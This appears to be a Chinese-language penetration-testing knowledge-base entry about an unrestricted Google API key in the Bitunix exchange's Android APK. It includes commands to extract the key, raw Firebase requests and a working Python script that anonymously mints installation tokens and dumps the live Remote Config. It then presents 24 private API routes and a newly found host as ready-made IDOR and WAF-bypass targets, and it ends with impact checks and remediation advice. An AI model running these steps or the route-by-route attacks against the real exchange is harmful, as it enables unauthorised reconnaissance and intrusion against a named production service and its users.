# Bitunix Android 4.2.0 APK 内置 Google API Key 未配应用限制 → 匿名读线上 Remote Config

> 本文的 Google API Key / refreshToken / JWT / fid 均已脱敏。复现时按第 2 节从目标 APK 现场提取，
> 不要向本文找原值；本文保留的项目号、appId、包名与域名均为公开/非机密标识。
> 本条的**独有价值不在"能匿名调 Firebase"这个结论**（同族结论见 KB 1072 / 1155 / 516），
> 而在于**线上 Remote Config 实际吐出来的东西**：新增的 API 宿主 + 24 条真实私有路由表。

## 0. 一句话结论

Bitunix 生产 APK（`io.bitunix.android` 4.2.0）内置的 Google API Key 只配了 API 限制、
**没有配「Android 应用（包名 + 签名 SHA-1）」限制**。因此零 Cookie / 零 OAuth / 零 Google 账号、
不带任何 `X-Android-*` 头，就能匿名打到 Firebase project `401352631890`（`uccex-6c2bf`）：

1. 匿名签发一条 installation（`fid` + `refreshToken` + 7 天 ES256 项目级 JWT）；
2. 用同一 key 匿名读取**线上生效**的 Remote Config：`state=UPDATE`、`templateVersion=93`、**51 条 entries**。

读出的配置直接给出了资产测绘与下一步攻击面：

| 键 | 价值 |
|---|---|
| `domain_url_list` | **`https://api.shiyishi.top` / `https://api.meimaobing.top` / `https://api.btu2v3g.com`** —— 第 3 个是线上新增宿主，APK 内置默认值里没有；属主 API 域自动切换通道，值得当同后端白标/备用入口测 |
| `h5_domain_url_list` | `www.bitunix.{site,fun,fans,link,top,plus}` 6 个 h5 镜像域；`h5_domain_switch_max_fail_count=5`、`h5_domain_switch_min_interval=10000`、`domain_switch_min_interval=60000` 给出切换策略 |
| `http_metric_reduce_path_list` | **24 条真实注册的私有路由正则**（提现地址、P2P 订单、子账号主用户、OSL 卡删除…），即 IDOR/越权测试的现成靶单 |
| `signRemoteConfigJson` / `buaguard_remote_config` | BUAGuard 灰度载荷：检测位全开（`detectionFlags=18446744073709551615`=0xFFFFFFFFFFFFFFFF，`detection_flags=-1`），签名 344B —— 说明风控/设备指纹链路已启用，扫目标被拦时先查这个 |
| `enable_http_metric` / `enable_network_quality` / `http_rtt_for_good` … | 客户端网络指标上报开关与阈值，解释为什么部分请求会被降采样/合并 |

影响边界（实测）：Firestore 默认库不存在、GCS 桶不存在、Firebase Storage 404，
**未取得用户数据**，故定级 medium。

## 1. 前置条件

- 目标 APK 公开可取：`bitunix.apk`（包名 `io.bitunix.android`，版本 4.2.0）。
- 出网可达 `*.googleapis.com`；**零 Google 账号、零 Cookie、零 OAuth**。
- 建议直连：`requests` 设 `trust_env=False` + `verify=False`，或 `curl --noproxy '*'`。
  （本环境若挂 TUN/fake-IP/全局代理，不这么做可能拿到代理拦截页，把 200/404 判反。）
- 节奏：逐发 ≥2s。`installations` 是**写操作**，每次用一次性 `fid`，禁止循环/批量。

## 2. 从 APK 取「四件套」

```bash
# ① Google API Key（39 字符，AIzaSy 开头）
python -c "import re;print(set(re.findall(rb'AIza[0-9A-Za-z_-]{35}',open('bitunix.apk','rb').read())))"

# ② 一次捞全 resources.arsc / dex 里的 Firebase 客户端配置（ASCII 串）
strings -a bitunix.apk \
 | grep -Eo '(AIza[0-9A-Za-z_-]{35}|[0-9]{12,13}|1:[0-9]{12,13}:android:[0-9a-f]{16,24}|[a-z0-9-]+\.(firebasestorage|appspot)\.(app|com))' \
 | sort -u
```

本目标实测取值（非机密，可直接用）：

| 字段 | 值 |
|---|---|
| Google API Key | `AIzaSyCap…<REDACTED>`（现场从 APK 取，全文见 finding 1716） |
| project_number / projectId | `401352631890` |
| project_id（Firestore/GCS 用） | `uccex-6c2bf` |
| mobilesdk_app_id | `1:401352631890:android:6b5d6d5e401e22e117e18b` |
| packageName | `io.bitunix.android` |
| appVersion | `4.2.0` |

## 3. 三步复现（实测原文）

### 3.1 一发定 key 归属（只读，先做）

```http
GET /identitytoolkit/v3/relyingparty/getProjectConfig?key=<KEY> HTTP/1.1
Host: www.googleapis.com
```

实测 `200 / 142B`：

```json
{"projectId":"401352631890",
 "authorizedDomains":["localhost","uccex-6c2bf.firebaseapp.com","uccex-6c2bf.web.app"]}
```

判读：`authorizedDomains` 里带 `localhost` 说明 Auth 已初始化（`redirect` 流程可从本地起）；
`*.firebaseapp.com / *.web.app` 存在但 Hosting 通常为空站点，别当资产。

### 3.2 匿名签发 installation（关键证据：无 `X-Android-*` 也 200）

```http
POST /v1/projects/401352631890/installations?key=<KEY> HTTP/1.1
Host: firebaseinstallations.googleapis.com
Content-Type: application/json

{"appId":"1:401352631890:android:6b5d6d5e401e22e117e18b",
 "authVersion":"FIS_v2",
 "fid":"<一次性16位hex>",
 "sdkVersion":"a:17.0.0"}
```

**不携带** `X-Android-Package` / `X-Android-Cert` / `Referer` / `Cookie` / OAuth。

实测 `200 / 627B`：

```json
{"name":"projects/401352631890/installations/<FID>",
 "fid":"<FID>",
 "refreshToken":"<REDACTED, len=112>",
 "authToken":{"token":"<ES256 JWT, payload {appId, exp:1794916025, fid, projectNumber:401352631890}>",
              "expiresIn":"604800s"}}
```

判据（两条同时成立即"key 未配应用限制"）：
1. 无 Android 头仍 `200`；
2. 返回了**项目级** JWT（payload 里 `projectNumber=401352631890`）—— 不是"随便给个 200"。

> 与 KB 516（TradingView）的区别：那边不带 Android 头是 `403 API_KEY_ANDROID_APP_BLOCKED`，
> 必须补包名 + 签名 SHA-1；本目标直接 200，走的是"未配限制"分支（KB 1072 / 1155 的形态）。

### 3.3 用同一 key 读线上 Remote Config（本条主产物）

```http
POST /v1/projects/401352631890/namespaces/firebase:fetch?key=<KEY> HTTP/1.1
Host: firebaseremoteconfig.googleapis.com
Content-Type: application/json

{"appInstanceId":"<上一步的 fid>",
 "appId":"1:401352631890:android:6b5d6d5e401e22e117e18b",
 "packageName":"io.bitunix.android",
 "languageCode":"en-US",
 "platformVersion":"34",
 "sdkVersion":"23.0.0",
 "appVersion":"4.2.0",
 "countryCode":"US",
 "timeZone":"UTC"}
```

实测 `200 / 5462B`：`state=UPDATE`、`templateVersion=93`、`51` 条 entries。
（`appInstanceId` 也可以直接用一个随机 probe 值；带真实 fid 只是让服务端按真实客户端下发。）

一条可复制的脚本（key 与 fid 现场替换；本目标落盘文件 `i68489/p2_install_rc.py`）：

```python
# -*- coding: utf-8 -*-
import json, time, hashlib, os, base64, requests
KEY  = "<GOOGLE_API_KEY>"      # 从 APK resources.arsc 取
NUM  = "401352631890"
APPID= "1:401352631890:android:6b5d6d5e401e22e117e18b"
S = requests.Session(); S.trust_env = False
S.headers.update({"User-Agent": os.environ.get("ARTEX_UA","Mozilla/5.0 (Windows NT 10.0; Win64; x64)"),
                  "Accept": "*/*"})

fid = hashlib.md5(os.urandom(12)).hexdigest()[:16]
r = S.post(f"https://firebaseinstallations.googleapis.com/v1/projects/{NUM}/installations?key={KEY}",
           data=json.dumps({"appId":APPID,"authVersion":"FIS_v2","fid":fid,"sdkVersion":"a:17.0.0"}),
           headers={"Content-Type":"application/json"}, timeout=30, verify=False)
inst = r.json(); real_fid = inst.get("fid", fid)
at = inst.get("authToken",{}).get("token","")
if at:
    print("[JWT payload]", base64.urlsafe_b64decode(at.split('.')[1]+'==').decode('utf-8','replace'))
time.sleep(2.5)

r = S.post(f"https://firebaseremoteconfig.googleapis.com/v1/projects/{NUM}/namespaces/firebase:fetch?key={KEY}",
           data=json.dumps({"appInstanceId":real_fid,"appId":APPID,"packageName":"io.bitunix.android",
                            "languageCode":"en-US","platformVersion":"34","sdkVersion":"23.0.0",
                            "appVersion":"4.2.0","countryCode":"US","timeZone":"UTC"}),
           headers={"Content-Type":"application/json"}, timeout=30, verify=False)
rc = r.json(); print("state", rc.get("state"), "tv", rc.get("templateVersion"), "entries", len(rc.get("entries",{})))
open("rc_live.json","w",encoding="utf-8").write(json.dumps(rc, ensure_ascii=False, indent=2))

# 两个 BUAGuard 载荷是 base64(JSON)，内层 payload 再 base64 → 明文能看到检测位
for k in ("signRemoteConfigJson","buaguard_remote_config"):
    if k in rc["entries"]:
        d = json.loads(base64.b64decode(rc["entries"][k]))
        print(k, d.get("version"), base64.b64decode(d["payload"]).decode(),
              "siglen", len(d.get("signature","")))
```

## 4. 本次读到的实际情报（可直接拿去打）

### 4.1 domain_url_list —— 新增 API 宿主

```json
[{"http_url":"https://api.shiyishi.top"},
 {"http_url":"https://api.meimaobing.top"},
 {"http_url":"https://api.btu2v3g.com"}]
```

- `api.btu2v3g.com` **不在 APK 内置默认值里**，是线上后加的第三个宿主 → 最可能是同后端的新白标/备用入口，
  优先测：同路径是否同 handler、Host 头替换后鉴权是否一致、证书 SAN、是否绕过既有 WAF 规则。
- `domain_switch_min_interval=60000`（60s）、`domain_switch_default_strategy_auto=true`：
  App 会在主域名失败后自动换池，解释了对主域封 IP 后仍能看到流量的现象。

### 4.2 h5_domain_url_list —— 6 个 h5 镜像域

```
https://www.bitunix.site  https://www.bitunix.fun   https://www.bitunix.fans
https://www.bitunix.link  https://www.bitunix.top   https://www.bitunix.plus
```

配合 `enable_h5_domain_switch=true`、`h5_domain_switch_max_fail_count=5`、
`h5_domain_switch_min_interval=10000`：h5 侧连续失败 5 次 / 10s 即切域。

### 4.3 http_metric_reduce_path_list —— 24 条真实私有路由（**核心靶单**）

```
card-trading/api/private/v1/osl/card/delete/[^/]+$
card-trading/api/private/v1/osl/order/order-check/[^/]+$
card-trading/osl/card/delete/[^/]+$
card-trading/osl/order/order-check/[^/]+$
api/private/v1/withdraw/address/[0-9]+$
api/v1/withdraw/address/[0-9]+$
financial/earn/config/card/display/[^/]+$
api/v2/subaccount/master/user/[0-9]+$
user/device/delete/[^/]+$
p2p/api/public/v1/order/appeal-order/list-appeal-reason/[^/]+$
p2p/order/appeal-order/list-appeal-reason/[^/]+$
p2p/api/private/v1/order/confirm-paid-order/[^/]+$
p2p/order/confirm-paid-order/[^/]+$
p2p/api/private/v1/order/confirm-received-order/[^/]+$
p2p/order/confirm-received-order/[^/]+$
p2p/api/private/v1/order/notify-receive-pay/[^/]+$
p2p/order/notify-receive-pay/[^/]+$
p2p/api/private/v1/order/cancel-appeal-order/[^/]+$
p2p/order/cancel-appeal-order/[^/]+$
p2p/api/private/v1/order/query-order/[^/]+$
p2p/order/query-order/[^/]+$
p2p/api/private/v1/order/update-order-cancel-waiting/[^/]+$
p2p/order/update-order-cancel-waiting/[^/]+$
activity/user/[0-9]+$
```

> 计数口径：finding 摘要记 25 条，落盘 `rc_live.json` 数组实测 **24 条**，以落盘为准。

用法：这是服务端真实注册、且被客户端网络指标模块显式匹配的路径（说明**每条都有实际调用**）。
每条都带 `{id}` 一类自增数字或任意字符串段 —— 天然是 IDOR / 越权测试位：
匿名先打（缺登录门最值钱，参考 KB 1096 / 1050 / 1057 的 bitunix 判据），
有号再打跨 uid。注意 `/api/v1/...` 与 `/api/private/v1/...` 成对出现，说明存在网关前缀差异，
同一 handler 可能两条路径都通。

### 4.4 BUAGuard 灰度载荷 —— 风控状态

```
signRemoteConfigJson     -> payload {"detectionFlags":18446744073709551615,"version":"1.0.3"}  sig 344B
buaguard_remote_config   -> payload {"detection_flags":-1,"version":"1.0.1"}                     sig 344B
bu_guard_open = true
```

`18446744073709551615 = 0xFFFFFFFFFFFFFFFF`、`-1` 都是**64 位全开**：设备指纹/风控检测位满配。
实战含义：打 bitunix 客户端面（登录、注册、下单、提现）时被 `code10146`/人机验证/静默失败拦，
先回来对一下这两个开关是否被灰度改过——它们就是风控是否全开的远端总闸。
签名 344B 说明载荷由服务端私钥签名、客户端只验签，**不能自己改位**（改了验签失败）。

其余可当行为情报的键：`enable_register_downgrading=false`（注册降级关闭）、
`google_login_is_under_maintenance_key=false`（Google 登录可用）、
`webview_preload_ssr_urls` = `/activity/{act-center,task-center,coupon-center,welfare-center}`、
`webview_new_container_url_regex=^/.*$`（webview 容器放行全部路径）、
`enable_ws_http_polling=true`（WS 失败回落 HTTP 轮询）。

## 5. 影响边界（实测阴性，必须写进报告）

| 面 | 请求 | 结果 | 结论 |
|---|---|---|---|
| Firestore | `GET firestore.googleapis.com/v1/projects/uccex-6c2bf/databases/(default)/documents/users?pageSize=1&key=<KEY>` | `404` `"The database (default) does not exist for project uccex-6c2bf"` | 库未建，无数据面 |
| Firebase Storage | `GET firebasestorage.googleapis.com/v0/b/uccex-6c2bf.appspot.com/o?key=<KEY>` | `404 {"error":{"code":404,"message":"Not Found."}}` | 桶不存在 |
| GCS | `GET storage.googleapis.com/uccex-6c2bf.appspot.com/` | `404 NoSuchBucket` | 桶不存在 |
| Identity Toolkit | `GET identitytoolkit/v3/relyingparty/getRecaptchaParam?key=<KEY>` | `200`（`recaptchaSiteKey=6LcMZR0U…`，`producerProjectNumber=551503664846`） | Auth 已初始化；**`accounts:signUp` 未测**，别写成"可匿名注册" |

→ 因此本条定性为：**客户端凭据可被任意第三方滥用 + 线上运营配置泄露（含待测资产与大范围私有路由）**，
不是用户数据泄露，medium。

## 6. 常见失败原因 / 误判

1. **`403 API_KEY_ANDROID_APP_BLOCKED`**：key 配了应用限制。转 KB 516：从同一 APK 取包名 +
   签名证书 SHA-1，补 `X-Android-Package` / `X-Android-Cert`（本目标不需要）。
2. **`403 API_KEY_SERVICE_BLOCKED`**（如 `Requests to this API ... are blocked`）：key 的 API 白名单
   不含该服务，换服务探，别判 key 失效。
3. **`{"state":"NO_TEMPLATE"}`**：是**成功**（key 有效、未受限、项目可达），只是没配模板。
4. **`API_KEY_INVALID`**：key 已轮换，结束。
5. **`400` + `appId` 相关**：`appId` 与 project number 不同源。本目标用真实 appId 即可；
   全 0 伪造 appId 在本项目未测（KB 1072 在别的项目验证过"不校验归属"）。
6. **代理误判**：`trust_env=False` / `--noproxy '*'` 必须加。TUN/fake-IP 环境下
   会把代理拦截页当成目标的 200/404，这是这类云 API 探测最大的假阳性来源。
7. **把"能匿名造 identity"写成"能读用户数据"**：先跑完第 5 节四个面，阴性也要写。

## 7. 修复建议

- 在该 key 上补「Android 应用限制」：包名 `io.bitunix.android` + 发布签名证书 SHA-1；
- 收紧「API 限制」白名单，只留业务实际调用的 API（`firebaseinstallations` / `firebaseremoteconfig` 对
  纯服务端下发场景可去掉客户端直连）；
- 敏感运营配置（域名池、私有路由表、风控开关）改服务端下发或加密下发，不接受客户端匿名拉取；
- 轮换 key 并清理异常 installation 记录（本次产生的 fid 属测试残留）。

## 8. 溯源

- 2026-11-10 (+08)，task#1 / finding_id 1716（verdict=verified，status=confirmed，medium）。
- 执行机：本机 Windows + python313 + requests（`trust_env=False`、`verify=False`），直连 `*.googleapis.com`，
  UA=`ARTEX_UA`，逐发 ≥2.2s，共 8 发，零 Cookie / 零 OAuth / 零 Google 账号。
- 产物：`app\data\tasks\1\i68489\{p1_run.jsonl,p1_form.py,p2_run.jsonl,p2_install_rc.py,inst_resp.json,rc_live.json,p3_run.jsonl,p3_boundary.py}`。
- 交叉参考：KB 1072（同形态完整方法论 + 数据面逐面探针表）、KB 1155（三态/白名单判定）、
  KB 516（配了限制时的包名+SHA-1 绕过）、KB 835（受限 key 读 RC）、
  KB 1047 / 975（key 可用 ≠ 有数据面）。
- 同靶标相关：KB 1096（legacy `/app` 命名空间缺登录门）、KB 1050（futures-toc-core 私有写口缺登录门）、
  KB 1057（`/app` 前缀透传路由注册 oracle）。